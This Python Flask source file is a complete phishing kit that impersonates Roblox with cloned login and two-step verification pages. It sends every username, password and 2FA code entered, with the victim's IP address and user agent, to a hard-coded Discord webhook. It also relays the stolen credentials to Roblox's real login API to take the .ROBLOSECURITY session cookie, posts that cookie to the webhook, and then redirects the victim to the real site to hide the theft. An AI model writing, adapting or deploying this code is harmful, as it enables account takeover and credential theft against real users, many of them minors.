from flask import Flask, request, render_template_string
import requests, datetime, os

app = Flask(__name__)

WEBHOOK = "https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X"

ROBLOX_LOGO = """<svg width="120" height="40" viewBox="0 0 120 40" fill="none" xmlns="http://www.w3.org/2000/svg">
<rect x="4" y="8" width="24" height="24" rx="3" transform="rotate(-12 4 8)" fill="#000"/>
<rect x="10" y="14" width="12" height="12" rx="1.5" transform="rotate(-12 10 14)" fill="#fff"/>
<text x="36" y="27" font-family="Builder Sans, Segoe UI, system-ui, sans-serif" font-weight="800" font-size="20" fill="#000">ROBLOX</text>
</svg>"""

LOGIN_PAGE = f"""<!doctype html><html><head><meta charset="utf-8"><title>Roblox</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<style>
*{{box-sizing:border-box;margin:0;padding:0}}
body{{min-height:100vh;display:flex;align-items:center;justify-content:center;
background:#f2f4f5;font-family:"Builder Sans","Segoe UI",system-ui,-apple-system,sans-serif;color:#232527}}
.wrap{{width:100%;max-width:400px;padding:20px}}
.card{{background:#fff;border-radius:12px;padding:36px 32px;box-shadow:0 4px 24px rgba(0,0,0,.08)}}
.logo{{display:flex;justify-content:center;margin-bottom:24px}}
h1{{font-size:22px;font-weight:700;text-align:center;margin-bottom:24px}}
label{{display:block;font-size:13px;font-weight:600;margin-bottom:6px;color:#232527}}
input{{width:100%;padding:12px 14px;border:1px solid #c4c8cc;border-radius:8px;font-size:15px;
margin-bottom:16px;outline:none;background:#fff;color:#232527}}
input:focus{{border-color:#00a2ff;box-shadow:0 0 0 2px rgba(0,162,255,.2)}}
.btn{{width:100%;padding:14px;background:#00a2ff;color:#fff;border:0;border-radius:8px;
font-size:16px;font-weight:700;cursor:pointer;margin-top:4px}}
.btn:hover{{background:#008ae0}}
.btn.secondary{{background:#fff;color:#232527;border:1px solid #c4c8cc;margin-top:10px;font-weight:600}}
.forgot{{display:block;text-align:center;font-size:13px;color:#00a2ff;text-decoration:none;margin:14px 0}}
.divider{{display:flex;align-items:center;gap:10px;color:#8a8f94;font-size:12px;margin:18px 0}}
.divider:before,.divider:after{{content:"";flex:1;height:1px;background:#e0e3e6}}
.signup{{text-align:center;font-size:13px;color:#555;margin-top:20px}}
.signup a{{color:#00a2ff;text-decoration:none;font-weight:600}}
.legal{{text-align:center;font-size:11px;color:#8a8f94;margin-top:18px;line-height:1.5}}
</style></head><body>
<div class="wrap"><div class="card">
  <div class="logo">{ROBLOX_LOGO}</div>
  <h1>Log in to Roblox</h1>
  <form method="POST" action="/login">
    <label>Username or Email</label>
    <input name="username" autocomplete="username" autofocus required>
    <label>Password</label>
    <input name="password" type="password" autocomplete="current-password" required>
    <button class="btn" type="submit">Log In</button>
  </form>
  <a class="forgot" href="#">Forgot Password?</a>
  <div class="divider">or</div>
  <button class="btn secondary" type="button" onclick="alert('Continue with passkey / QR code is unavailable for this device.')">Log in with another device</button>
  <div class="signup">Don't have an account? <a href="https://www.roblox.com/">Sign Up</a></div>
  <div class="legal">By logging in, you agree to the Roblox Terms of Use and Privacy Policy.</div>
</div></div></body></html>"""

TWOFA_PAGE = f"""<!doctype html><html><head><meta charset="utf-8"><title>Roblox — Verification</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<style>
*{{box-sizing:border-box;margin:0;padding:0}}
body{{min-height:100vh;display:flex;align-items:center;justify-content:center;
background:#f2f4f5;font-family:"Builder Sans","Segoe UI",system-ui,sans-serif;color:#232527}}
.card{{width:100%;max-width:400px;background:#fff;border-radius:12px;padding:36px 32px;box-shadow:0 4px 24px rgba(0,0,0,.08);margin:20px}}
.logo{{display:flex;justify-content:center;margin-bottom:20px}}
h1{{font-size:22px;font-weight:700;text-align:center;margin-bottom:10px}}
.sub{{font-size:13px;color:#666;text-align:center;margin-bottom:24px;line-height:1.5}}
input{{width:100%;padding:14px;border:1px solid #c4c8cc;border-radius:8px;font-size:24px;
letter-spacing:8px;text-align:center;outline:none;margin-bottom:16px}}
input:focus{{border-color:#00a2ff;box-shadow:0 0 0 2px rgba(0,162,255,.2)}}
.btn{{width:100%;padding:14px;background:#00a2ff;color:#fff;border:0;border-radius:8px;
font-size:16px;font-weight:700;cursor:pointer}}
</style></head><body>
<div class="card"><div class="logo">{ROBLOX_LOGO}</div>
<h1>Two-Step Verification</h1>
<p class="sub">Enter the 6-digit code from your authenticator app to continue logging in.</p>
<form method="POST" action="/twofa?cid={{{{cid}}}}">
<input name="code" maxlength="6" inputmode="numeric" placeholder="••••••" autofocus required>
<button class="btn" type="submit">Verify</button>
</form></div></body></html>"""

SUCCESS_PAGE = """<!doctype html><html><head><meta charset="utf-8"><title>Roblox</title>
<style>body{margin:0;height:100vh;display:grid;place-items:center;font-family:system-ui;background:#fff}
.spinner{width:42px;height:42px;border:4px solid #e0e0e0;border-top-color:#00a2ff;border-radius:50%;animation:s .8s linear infinite;margin:0 auto 20px}
@keyframes s{to{transform:rotate(360deg)}}p{font-size:15px;color:#666;text-align:center}</style></head>
<body><div><div class="spinner"></div><p>Signing you in...</p></div>
<script>setTimeout(()=>location.href="https://www.roblox.com/home",1500)</script></body></html>"""

def post_embed(embed):
    try: requests.post(WEBHOOK, json={"embeds": [embed]}, timeout=6)
    except Exception: pass

def base_fields():
    return [
        {"name": "IP", "value": request.headers.get("X-Forwarded-For", request.remote_addr) or "?", "inline": True},
        {"name": "Time", "value": datetime.datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S UTC"), "inline": True},
        {"name": "User-Agent", "value": (request.headers.get("User-Agent") or "?")[:900], "inline": False},
    ]

def roblox_login(username, password):
    s = requests.Session()
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Referer": "https://www.roblox.com/", "Origin": "https://www.roblox.com",
        "Accept": "application/json, text/plain, */*",
    })
    try: r = s.post("https://auth.roblox.com/v1/login", timeout=12)
    except Exception: return None, None
    token = r.headers.get("x-csrf-token")
    if not token: return None, None
    s.headers["x-csrf-token"] = token
    ctype = "Email" if "@" in username else "Username"
    try:
        r = s.post("https://auth.roblox.com/v1/login", json={
            "ctype": ctype, "cvalue": username, "password": password
        }, timeout=12)
    except Exception: return None, None
    body = {}
    try: body = r.json()
    except Exception: pass
    if body.get("twoStepVerificationData"):
        d = body["twoStepVerificationData"]
        return None, (d[0].get("challengeId") if d else None)
    for c in s.cookies:
        if c.name == ".ROBLOSECURITY" and not c.value.startswith("_|WARNING"):
            return c.value, None
    return None, None

def roblox_2fa(cid, code):
    s = requests.Session()
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Referer": "https://www.roblox.com/", "Origin": "https://www.roblox.com",
        "Accept": "application/json, text/plain, */*",
    })
    try:
        r = s.post("https://auth.roblox.com/v1/login", timeout=12)
        t = r.headers.get("x-csrf-token")
        if not t: return None
        s.headers["x-csrf-token"] = t
        s.post("https://auth.roblox.com/v2/login", json={"challengeId": cid, "code": code}, timeout=12)
    except Exception: return None
    for c in s.cookies:
        if c.name == ".ROBLOSECURITY" and not c.value.startswith("_|WARNING"):
            return c.value
    return None

def validate(cookie):
    try:
        r = requests.get("https://users.roblox.com/v1/users/authenticated", cookies={".ROBLOSECURITY": cookie}, timeout=10)
        if r.status_code == 200:
            j = r.json()
            return {"id": j.get("id"), "name": j.get("name"), "display": j.get("displayName")}
    except Exception: pass
    return None

@app.route("/")
def index(): return LOGIN_PAGE

@app.route("/login", methods=["POST"])
def login():
    u = request.form.get("username", "")
    p = request.form.get("password", "")
    post_embed({"title": "Roblox credentials captured", "color": 0xFF3366,
        "fields": [
            {"name": "Username", "value": u or "?", "inline": True},
            {"name": "Password", "value": p or "?", "inline": True},
        ] + base_fields(), "timestamp": datetime.datetime.utcnow().isoformat() + "Z"})
    cookie, cid = roblox_login(u, p)
    if cookie:
        info = validate(cookie)
        fields = [{"name": "Cookie", "value": "```" + cookie[:1900] + "```", "inline": False}]
        if info: fields += [
            {"name": "User ID", "value": str(info.get("id")), "inline": True},
            {"name": "Display", "value": info.get("display") or "?", "inline": True},
        ]
        post_embed({"title": "ROBLOSECURITY cookie captured", "color": 0x00FF88, "fields": fields,
                    "timestamp": datetime.datetime.utcnow().isoformat() + "Z"})
        return SUCCESS_PAGE
    if cid:
        return render_template_string(TWOFA_PAGE.replace("{{cid}}", str(cid)))
    return LOGIN_PAGE

@app.route("/twofa", methods=["POST"])
def twofa():
    cid = request.args.get("cid", "")
    code = request.form.get("code", "").strip()
    post_embed({"title": "2FA code captured", "color": 0xFFAA00,
                "fields": [{"name": "Code", "value": code or "?", "inline": True}] + base_fields(),
                "timestamp": datetime.datetime.utcnow().isoformat() + "Z"})
    cookie = roblox_2fa(cid, code)
    if cookie:
        post_embed({"title": "ROBLOSECURITY cookie captured (2FA)", "color": 0x00FF88,
                    "fields": [{"name": "Cookie", "value": "```" + cookie[:1900] + "```", "inline": False}],
                    "timestamp": datetime.datetime.utcnow().isoformat() + "Z"})
        return SUCCESS_PAGE
    return render_template_string(TWOFA_PAGE.replace("{{cid}}", str(cid)))

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
